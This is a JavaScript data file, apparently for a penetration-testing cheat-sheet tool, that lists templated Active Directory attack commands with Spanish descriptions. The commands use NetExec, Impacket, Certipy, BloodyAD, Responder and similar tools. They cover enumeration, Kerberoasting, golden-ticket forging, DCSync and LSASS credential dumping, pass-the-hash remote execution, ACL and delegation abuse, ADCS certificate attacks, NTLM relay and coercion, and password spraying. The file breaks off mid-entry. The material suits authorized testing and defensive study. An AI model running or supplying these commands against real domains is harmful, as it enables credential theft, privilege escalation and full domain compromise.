const commandsData = [

    // ==========================================
    // LINUX - RECONNAISSANCE & ENUMERATION
    // ==========================================
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec SMB Auth (Cleartext)",
        description: "Comprobar credenciales válidas por SMB y verificar si es administrador (Pwn3d!).",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec SMB Auth (Pass-The-Hash)",
        description: "Autenticación SMB usando un hash NTLM.",
        command: "nxc smb {fqdn} -u '{user}' -H '{hash}'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec WinRM Auth",
        description: "Verificar acceso WinRM con credenciales en texto plano.",
        command: "nxc winrm {fqdn} -u '{user}' -p '{password}'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec RDP Auth",
        description: "Verificar acceso RDP con credenciales.",
        command: "nxc rdp {fqdn} -u '{user}' -p '{password}'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec LDAP Auth",
        description: "Verificar credenciales contra LDAP del Domain Controller.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Users (SMB, sin creds)",
        description: "Enumerar usuarios del dominio sin credenciales vía SMB (RID Brute).",
        command: "nxc smb {fqdn} -u '' -p '' --rid-brute"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Shares",
        description: "Listar recursos compartidos SMB accesibles.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --shares"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Sessions",
        description: "Listar sesiones activas en el host remoto.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --sessions"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Domain Users via LDAP",
        description: "Enumerar usuarios del dominio usando LDAP con credenciales.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --users"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Domain Groups via LDAP",
        description: "Enumerar grupos del dominio usando LDAP.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --groups"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Password Policy",
        description: "Obtener la política de contraseñas del dominio.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --pass-pol"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Logged Users",
        description: "Ver usuarios con sesión activa en el sistema remoto.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --loggedon-users"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Enum Local Admins",
        description: "Listar los administradores locales del sistema remoto.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --local-groups"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec LAPS Dump",
        description: "Extraer contraseñas LAPS si el usuario tiene permisos de lectura.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --laps"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec gMSA Dump",
        description: "Extraer contraseñas de Group Managed Service Accounts (gMSA).",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --gmsa"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "NetExec Bloodhound Ingestor",
        description: "Recolectar datos para BloodHound directamente con NetExec.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --bloodhound -c All -ns {fqdn}"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "BloodHound-Python Ingestor",
        description: "Recolectar todos los datos del dominio para BloodHound desde Linux.",
        command: "bloodhound-python -u '{user}' -p '{password}' -ns {fqdn} -d {domain} -c All"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "BloodHound-Python (Pass-The-Hash)",
        description: "Recolectar datos de BloodHound usando un hash NTLM.",
        command: "bloodhound-python -u '{user}' --hashes :{hash} -ns {fqdn} -d {domain} -c All"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "RustHound Ingestor",
        description: "Alternativa a BloodHound-Python en Rust, más rápida y con soporte para ADCS.",
        command: "rusthound -d {domain} -u '{user}@{domain}' -p '{password}' -i {fqdn} -o ./bh-output/"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "RustHound (ADCS Mode)",
        description: "Recolectar datos incluyendo información de Certificate Services (ADCS).",
        command: "rusthound -d {domain} -u '{user}@{domain}' -p '{password}' -i {fqdn} -o ./bh-output/ --adcs"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Dump All Objects",
        description: "Volcar todos los objetos del dominio mediante LDAP (requiere credenciales).",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'DC={domain_part1},DC={domain_part2}' '(objectClass=*)' > ldap_dump.txt"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Enum Users",
        description: "Enumerar todos los usuarios del dominio via LDAP.",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'DC={domain_part1},DC={domain_part2}' '(objectClass=user)' sAMAccountName description memberOf"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Find AdminSDHolder Users",
        description: "Buscar usuarios protegidos por AdminSDHolder (AdminCount=1).",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'DC={domain_part1},DC={domain_part2}' '(&(objectClass=user)(adminCount=1))' sAMAccountName"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Find Kerberoastable Users (SPN)",
        description: "Buscar cuentas con SPN configurado (candidatas a Kerberoasting).",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'DC={domain_part1},DC={domain_part2}' '(&(objectClass=user)(servicePrincipalName=*))' sAMAccountName servicePrincipalName"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Find AS-REP Roastable (No PreAuth)",
        description: "Buscar usuarios con DONT_REQUIRE_PREAUTH habilitado.",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'DC={domain_part1},DC={domain_part2}' '(&(objectClass=user)(userAccountControl:1.2.840.113549.1.1.11:=4194304))' sAMAccountName"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Enum Domain Controllers",
        description: "Identificar los Domain Controllers del dominio.",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'OU=Domain Controllers,DC={domain_part1},DC={domain_part2}' '(objectClass=computer)' name dNSHostName"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Enum GPOs",
        description: "Enumerar todos los Group Policy Objects del dominio.",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'CN=Policies,CN=System,DC={domain_part1},DC={domain_part2}' '(objectClass=groupPolicyContainer)' displayName gPCFileSysPath"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "ldapsearch: Enum Trusts",
        description: "Enumerar las confianzas de dominio (Domain Trusts).",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'CN=System,DC={domain_part1},DC={domain_part2}' '(objectClass=trustedDomain)' name trustDirection trustType"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "PowerView.py: Get Users",
        description: "Enumerar usuarios del dominio con PowerView.py.",
        command: "python3 powerview.py {domain}/{user}:{password}@{fqdn} 'Get-DomainUser'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "PowerView.py: Get DomainComputers",
        description: "Enumerar equipos del dominio con PowerView.py.",
        command: "python3 powerview.py {domain}/{user}:{password}@{fqdn} 'Get-DomainComputer'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "PowerView.py: Get DomainGroups",
        description: "Enumerar grupos del dominio y sus miembros.",
        command: "python3 powerview.py {domain}/{user}:{password}@{fqdn} 'Get-DomainGroupMember -Identity \"Domain Admins\"'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "PowerView.py: Find-DomainLocalGroupMember",
        description: "Buscar membresías en grupos locales a través de todo el dominio.",
        command: "python3 powerview.py {domain}/{user}:{password}@{fqdn} 'Find-DomainLocalGroupMember'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "Impacket: GetADUsers",
        description: "Listar todos los usuarios del dominio con Impacket.",
        command: "impacket-GetADUsers -all {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "Impacket: lookupsid (RID Cycling)",
        description: "Enumerar usuarios y grupos mediante RID Cycling sin credenciales (sesión nula).",
        command: "impacket-lookupsid {domain}/guest@{fqdn} -no-pass"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "Enum4linux-ng",
        description: "Enumeración completa de un host Windows/Samba (usuarios, shares, políticas, etc.).",
        command: "enum4linux-ng -A {fqdn} -u '{user}' -p '{password}'"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "Kerbrute: User Enumeration",
        description: "Enumerar usuarios válidos del dominio mediante Kerberos pre-auth (sin bloqueo de cuentas).",
        command: "kerbrute userenum --dc {fqdn} -d {domain} users.txt"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "CrackMapExec: Enum MSSQL",
        description: "Enumerar instancias MSSQL y verificar acceso.",
        command: "nxc mssql {fqdn} -u '{user}' -p '{password}' --local-auth"
    },
    {
        os: "linux",
        category: "Enumeration",
        title: "Impacket: mssqlclient",
        description: "Conectarse a una instancia MSSQL para ejecución de comandos.",
        command: "impacket-mssqlclient {domain}/{user}:{password}@{fqdn} -windows-auth"
    },

    // ==========================================
    // LINUX - KERBEROS ATTACKS
    // ==========================================
    {
        os: "linux",
        category: "Kerberos",
        title: "AS-REP Roasting (Impacket)",
        description: "Solicitar TGT para usuarios sin preautenticación Kerberos y obtener el hash a crackear.",
        command: "impacket-GetNPUsers {domain}/ -usersfile users.txt -format hashcat -outputfile hashes.asreproast -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "AS-REP Roasting (NetExec)",
        description: "AS-REP Roasting usando NetExec con credenciales o lista de usuarios.",
        command: "nxc ldap {fqdn} -u users.txt -p '' --asreproast hashes.asreproast"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Kerberoasting (Impacket)",
        description: "Extraer TGS para cuentas de servicio (SPN) para crackear offline.",
        command: "impacket-GetUserSPNs {domain}/{user}:{password} -request -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Kerberoasting (NetExec)",
        description: "Kerberoasting con NetExec, guardando hashes para hashcat.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --kerberoasting hashes.kerberoast"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Kerbrute: Password Spray",
        description: "Realizar password spray contra el servicio Kerberos (sin bloqueo si se hace bien).",
        command: "kerbrute passwordspray --dc {fqdn} -d {domain} users.txt '{password}'"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: getTGT",
        description: "Obtener un TGT (Ticket Granting Ticket) para un usuario.",
        command: "impacket-getTGT {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: getTGT (Pass-The-Hash)",
        description: "Obtener un TGT usando un hash NTLM.",
        command: "impacket-getTGT {domain}/{user} -hashes :{hash} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: getST (S4U2Self/S4U2Proxy)",
        description: "Obtener un Service Ticket en nombre de otro usuario (para ataques de delegación).",
        command: "impacket-getST {domain}/{user}:{password} -spn 'cifs/{fqdn}' -impersonate Administrator -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: ticketer (Golden Ticket)",
        description: "Forjar un Golden Ticket usando el hash NTLM de krbtgt.",
        command: "impacket-ticketer -nthash {krbtgt_hash} -domain-sid {domain_sid} -domain {domain} Administrator"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: ticketer (Silver Ticket)",
        description: "Forjar un Silver Ticket para un servicio específico usando el hash de la cuenta de servicio.",
        command: "impacket-ticketer -nthash {service_hash} -domain-sid {domain_sid} -domain {domain} -spn 'cifs/{fqdn}' Administrator"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Impacket: raiseChild (Domain Escalation)",
        description: "Escalar privilegios desde un dominio hijo a dominio padre (Trust Escalation).",
        command: "impacket-raiseChild -target-exec {parent_dc} {domain}/{user}:{password}"
    },
    {
        os: "linux",
        category: "Kerberos",
        title: "Export KRB5CCNAME (Pass-The-Ticket)",
        description: "Exportar el ticket .ccache para usarlo con herramientas de Impacket.",
        command: "export KRB5CCNAME=/path/to/ticket.ccache\nimpacket-psexec {domain}/Administrator@{fqdn} -k -no-pass"
    },

    // ==========================================
    // LINUX - CREDENTIAL DUMPING
    // ==========================================
    {
        os: "linux",
        category: "Credential Dumping",
        title: "Impacket: secretsdump (DCSync)",
        description: "Volcar todos los hashes del dominio usando DCSync (requiere DA o privilegios de replicación).",
        command: "impacket-secretsdump {domain}/{user}:{password}@{fqdn} -just-dc"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "Impacket: secretsdump (SAM/LSA remoto)",
        description: "Volcar hashes SAM y secretos LSA remotamente usando credenciales de admin local.",
        command: "impacket-secretsdump {domain}/{user}:{password}@{fqdn}"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "Impacket: secretsdump (Pass-The-Hash)",
        description: "DCSync usando un hash NTLM en lugar de contraseña.",
        command: "impacket-secretsdump {domain}/{user}@{fqdn} -hashes :{hash} -just-dc"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "Impacket: secretsdump (Solo un usuario)",
        description: "Extraer el hash de un usuario específico via DCSync.",
        command: "impacket-secretsdump {domain}/{user}:{password}@{fqdn} -just-dc-user krbtgt"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "NetExec: secretsdump (DCSync)",
        description: "Realizar DCSync con NetExec.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --ntds"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "NetExec: Dump SAM",
        description: "Volcar la base de datos SAM (hashes locales) remotamente.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --sam"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "NetExec: Dump LSA",
        description: "Volcar los secretos LSA remotamente.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' --lsa"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "NetExec: Dump LSASS (módulo procdump)",
        description: "Crear dump de LSASS remotamente usando el módulo procdump de NetExec.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' -M procdump"
    },
    {
        os: "linux",
        category: "Credential Dumping",
        title: "NetExec: Módulo Lsassy",
        description: "Volcar credenciales de LSASS remotamente usando lsassy.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' -M lsassy"
    },

    // ==========================================
    // LINUX - REMOTE ACCESS & LATERAL MOVEMENT
    // ==========================================
    {
        os: "linux",
        category: "Remote Access",
        title: "Evil-WinRM (Cleartext)",
        description: "Conexión remota por WinRM usando credenciales en texto plano.",
        command: "evil-winrm -i {fqdn} -u '{user}' -p '{password}'"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Evil-WinRM (Pass-The-Hash)",
        description: "Conexión remota por WinRM usando un hash NTLM.",
        command: "evil-winrm -i {fqdn} -u '{user}' -H '{hash}'"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Evil-WinRM (Pass-The-Ticket)",
        description: "Conexión WinRM usando un ticket Kerberos exportado.",
        command: "KRB5CCNAME=/path/to/ticket.ccache evil-winrm -i {fqdn} -r {domain}"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Impacket: psexec (Cleartext)",
        description: "Ejecución remota de comandos via SMB con semi-interactive shell.",
        command: "impacket-psexec {domain}/{user}:{password}@{fqdn}"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Impacket: psexec (Pass-The-Hash)",
        description: "Ejecución remota de comandos via SMB usando hash NTLM.",
        command: "impacket-psexec {domain}/{user}@{fqdn} -hashes :{hash}"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Impacket: wmiexec",
        description: "Ejecución remota de comandos via WMI (sin crear servicios, más sigiloso).",
        command: "impacket-wmiexec {domain}/{user}:{password}@{fqdn}"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Impacket: smbexec",
        description: "Ejecución remota de comandos via SMB usando un servicio temporal.",
        command: "impacket-smbexec {domain}/{user}:{password}@{fqdn}"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Impacket: atexec",
        description: "Ejecución remota de comandos via Task Scheduler (at.exe).",
        command: "impacket-atexec {domain}/{user}:{password}@{fqdn} 'whoami'"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "NetExec: Command Execution (SMB)",
        description: "Ejecutar un comando en el sistema remoto vía SMB.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' -x 'whoami /all'"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "NetExec: PowerShell Execution (SMB)",
        description: "Ejecutar un comando PowerShell en el sistema remoto vía SMB.",
        command: "nxc smb {fqdn} -u '{user}' -p '{password}' -X 'Get-Process'"
    },
    {
        os: "linux",
        category: "Remote Access",
        title: "Impacket: smbclient",
        description: "Acceder a recursos compartidos SMB de forma interactiva.",
        command: "impacket-smbclient {domain}/{user}:{password}@{fqdn}"
    },

    // ==========================================
    // LINUX - ACL / DACL ABUSE
    // ==========================================
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: Add User to Group",
        description: "Agregar un usuario a un grupo del dominio abusando de permisos GenericWrite/GenericAll.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' add groupMember '{target_group}' '{target_user}'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: Reset User Password",
        description: "Cambiar la contraseña de un usuario abusando de permisos ForceChangePassword.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' set password '{target_user}' 'NewP@ssword123'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: Set SPN (Targeted Kerberoasting)",
        description: "Establecer un SPN en un usuario objetivo para luego kerberoastearlo.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' set object '{target_user}' servicePrincipalName -v 'http/fake.{domain}'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: Set msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD)",
        description: "Configurar Resource-Based Constrained Delegation para una cuenta controlada.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' set rbcd '{target_computer}' '{attacker_computer}'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: DCSync Rights (Add Replication Perms)",
        description: "Otorgar permisos de DCSync a un usuario abusando de WriteDACL sobre el dominio.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' add dcsync '{target_user}'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: Disable Account Protections (Don't Expire Password)",
        description: "Modificar atributos UAC en una cuenta de usuario.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' set uac '{target_user}' -f DONT_EXPIRE_PASSWORD"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "BloodyAD: Get Object ACL",
        description: "Ver las ACEs aplicadas a un objeto del directorio.",
        command: "bloodyAD --host {fqdn} -d {domain} -u '{user}' -p '{password}' get object '{target_object}' --attr nTSecurityDescriptor"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "PowerView.py: Get-ObjectACL",
        description: "Ver las ACLs de un objeto del dominio (usuarios, grupos, OUs).",
        command: "python3 powerview.py {domain}/{user}:{password}@{fqdn} 'Get-ObjectAcl -SamAccountName {target_user} -ResolveGUIDs'"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "Impacket: owneredit (Change Owner)",
        description: "Cambiar el propietario de un objeto AD abusando de WriteOwner.",
        command: "impacket-owneredit -action write -new-owner '{user}' -target '{target_user}' {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "Impacket: dacledit (Add DCSync Rights)",
        description: "Añadir derechos de replicación (DCSync) a un usuario usando dacledit.",
        command: "impacket-dacledit -action write -rights DCSync -principal '{user}' -target-dn 'DC={domain_part1},DC={domain_part2}' {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "ldapmodify: Add User to Group",
        description: "Añadir un usuario a un grupo directamente mediante una modificación LDAP.",
        command: "ldapmodify -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' << EOF\ndn: CN={target_group},CN=Users,DC={domain_part1},DC={domain_part2}\nchangetype: modify\nadd: member\nmember: CN={target_user},CN=Users,DC={domain_part1},DC={domain_part2}\nEOF"
    },
    {
        os: "linux",
        category: "ACL Abuse",
        title: "ldapmodify: Reset Password",
        description: "Resetear la contraseña de un usuario directamente via LDAP.",
        command: "ldappasswd -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -s 'NewP@ssword123' 'CN={target_user},CN=Users,DC={domain_part1},DC={domain_part2}'"
    },

    // ==========================================
    // LINUX - DELEGATION ATTACKS
    // ==========================================
    {
        os: "linux",
        category: "Delegation Attacks",
        title: "Enum: Unconstrained Delegation (ldapsearch)",
        description: "Buscar equipos con Delegación Sin Restricciones configurada.",
        command: "ldapsearch -H ldap://{fqdn} -D '{user}@{domain}' -w '{password}' -b 'DC={domain_part1},DC={domain_part2}' '(&(objectCategory=computer)(userAccountControl:1.2.840.113549.1.1.11:=524288))' dNSHostName"
    },
    {
        os: "linux",
        category: "Delegation Attacks",
        title: "Enum: Constrained Delegation (NetExec)",
        description: "Buscar cuentas con Delegación Restringida (msDS-AllowedToDelegateTo).",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' --trusted-for-delegation"
    },
    {
        os: "linux",
        category: "Delegation Attacks",
        title: "Impacket: getST (Constrained Delegation Abuse)",
        description: "Abusar de Constrained Delegation para impersonar a Administrator en un servicio.",
        command: "impacket-getST -spn 'cifs/{fqdn}' -impersonate 'Administrator' {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Delegation Attacks",
        title: "RBCD Attack: Add Computer Account",
        description: "Crear una cuenta de equipo controlada para el ataque RBCD (requiere MachineAccountQuota > 0).",
        command: "impacket-addcomputer {domain}/{user}:{password} -computer-name 'ATTACKER$' -computer-pass 'P@ssword123' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Delegation Attacks",
        title: "RBCD Attack: Set msDS-AllowedToActOnBehalfOfOtherIdentity",
        description: "Configurar el atributo RBCD en el equipo objetivo apuntando a nuestra cuenta controlada.",
        command: "impacket-rbcd -action write -delegate-from 'ATTACKER$' -delegate-to '{target_computer}$' {domain}/{user}:{password} -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Delegation Attacks",
        title: "RBCD Attack: getST (Impersonación Final)",
        description: "Obtener ST impersonando a Administrator en el equipo objetivo via S4U2Self+S4U2Proxy.",
        command: "impacket-getST -spn 'cifs/{target_computer}.{domain}' -impersonate 'Administrator' {domain}/'ATTACKER$':'P@ssword123' -dc-ip {fqdn}"
    },

    // ==========================================
    // LINUX - ADCS ATTACKS (Certificate Services)
    // ==========================================
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: Enum Templates",
        description: "Enumerar todas las plantillas de certificado y encontrar las vulnerables.",
        command: "certipy find -u '{user}@{domain}' -p '{password}' -dc-ip {fqdn} -vulnerable -stdout"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC1 (Request Cert as Another User)",
        description: "Abusar de ESC1 para solicitar un certificado en nombre de otro usuario (ej. Administrator).",
        command: "certipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -upn 'administrator@{domain}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: Authenticate (Get TGT from Cert)",
        description: "Autenticar con un certificado para obtener un TGT y el hash NTLM del usuario.",
        command: "certipy auth -pfx administrator.pfx -domain {domain} -username administrator -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: Use TGT (Pass-The-Ticket)",
        description: "Usar un TGT previamente exportado en KRB5CCNAME para ejecutar ataques ADCS vía Kerberos (sin contraseña).",
        command: "export KRB5CCNAME=administrator.ccache\ncertipy req -k -no-pass -ca '{ca_name}' -template '{template_name}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC4 (Template Write Permissions)",
        description: "Modificar una plantilla vulnerable (ESC4) para convertirla en ESC1 y solicitar cert.",
        command: "certipy template -u '{user}@{domain}' -p '{password}' -template '{template_name}' -save-old -dc-ip {fqdn}\ncertipy req -u '{user}@{domain}' -p '{password}' -ca '{ca_name}' -template '{template_name}' -upn 'administrator@{domain}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "Certipy: ESC8 (NTLM Relay to ADCS Web Enrollment)",
        description: "Relayar una autenticación NTLM a la interfaz web de ADCS para obtener un certificado.",
        command: "certipy relay -ca {ca_fqdn} -template DomainController"
    },
    {
        os: "linux",
        category: "ADCS Attacks",
        title: "NetExec: ADCS Enum",
        description: "Enumerar Certificate Authorities del dominio con NetExec.",
        command: "nxc ldap {fqdn} -u '{user}' -p '{password}' -M adcs"
    },

    // ==========================================
    // LINUX - NTLM RELAY & COERCE ATTACKS
    // ==========================================
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Responder (Capture Hashes)",
        description: "Envenenar LLMNR/NBT-NS/mDNS para capturar hashes NTLMv2 en la red.",
        command: "responder -I eth0 -v"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Responder (Solo Escucha, sin Envenenar)",
        description: "Ejecutar Responder en modo análisis sin envenenar (para preparar relay).",
        command: "responder -I eth0 -A"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Impacket: ntlmrelayx (Relay to SMB)",
        description: "Relayar autenticaciones NTLM capturadas a hosts SMB para ejecutar comandos.",
        command: "impacket-ntlmrelayx -tf targets.txt -smb2support -c 'whoami'"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Impacket: ntlmrelayx (Relay to LDAP - DCSync)",
        description: "Relayar NTLM a LDAP para añadir privilegios de DCSync.",
        command: "impacket-ntlmrelayx -t ldap://{fqdn} --escalate-user '{user}'"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Impacket: ntlmrelayx (Relay to LDAPS - Shadow Credentials)",
        description: "Relayar NTLM a LDAPS para inyectar Shadow Credentials en la cuenta víctima.",
        command: "impacket-ntlmrelayx -t ldaps://{fqdn} --shadow-credentials --shadow-target '{target_computer}$'"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Coerce: PetitPotam",
        description: "Forzar la autenticación NTLM del DC hacia nuestro listener (coerce).",
        command: "python3 PetitPotam.py -u '{user}' -p '{password}' -d {domain} {attacker_ip} {fqdn}"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Coerce: Coercer Tool",
        description: "Herramienta unificada para forzar autenticaciones NTLM usando múltiples vulnerabilidades.",
        command: "coercer coerce -u '{user}' -p '{password}' -d {domain} -l {attacker_ip} -t {fqdn}"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "Coerce: PrinterBug (SpoolSample)",
        description: "Abusar del Spooler de impresión para forzar autenticación NTLM del DC.",
        command: "python3 dementor.py -d {domain} -u '{user}' -p '{password}' {attacker_ip} {fqdn}"
    },
    {
        os: "linux",
        category: "NTLM Relay & Coerce",
        title: "mitm6 (IPv6 DNS Takeover)",
        description: "Envenenar DNS IPv6 para redirigir tráfico y capturar credenciales (combinado con ntlmrelayx).",
        command: "mitm6 -d {domain} -i eth0"
    },

    // ==========================================
    // LINUX - SHADOW CREDENTIALS & CERTIFICATE-BASED AUTH
    // ==========================================
    {
        os: "linux",
        category: "Shadow Credentials",
        title: "Certipy: Shadow Credentials (Add Key Credential)",
        description: "Añadir Key Credentials a un objeto (msDS-KeyCredentialLink) para autenticación via cert.",
        command: "certipy shadow auto -u '{user}@{domain}' -p '{password}' -account '{target_user}' -dc-ip {fqdn}"
    },
    {
        os: "linux",
        category: "Shadow Credentials",
        title: "PyWhisker: Add Shadow Credential",
        description: "Añadir Shadow Credentials usando pyWhisker.",
        command: "python3 pywhisker.py -d {domain} -u '{user}' -p '{password}' --target '{target_user}' --action add"
    },
    {
        os: "linux",
        category: "Shadow Credentials",
        title: "PKINITtools: Authenticate (PKINIT + NTLM)",
        description: "Autenticarse con un certificado via PKINIT para obtener el hash NTLM.",
        command: "python3 gettgtpkinit.py {domain}/{target_user} output.ccache -cert-pfx {target_user}.pfx\npython3 getnthash.py {domain}/{target_user} -key {session_key}"
    },

    // ==========================================
    // LINUX - PASSWORD ATTACKS
    // ==========================================
    {
        os: "linux",
        category: "Password Attacks",
        title: "Kerbrute: Password Spray (Kerberos)",
        description: "Password spray contra el puerto Kerberos (88) para evitar logs de fallos de NTLM.",
        command: "kerbrute passwordspray --dc {fqdn} -d {domain} users.txt '{password}'"
    },
    {
        os: "linux",
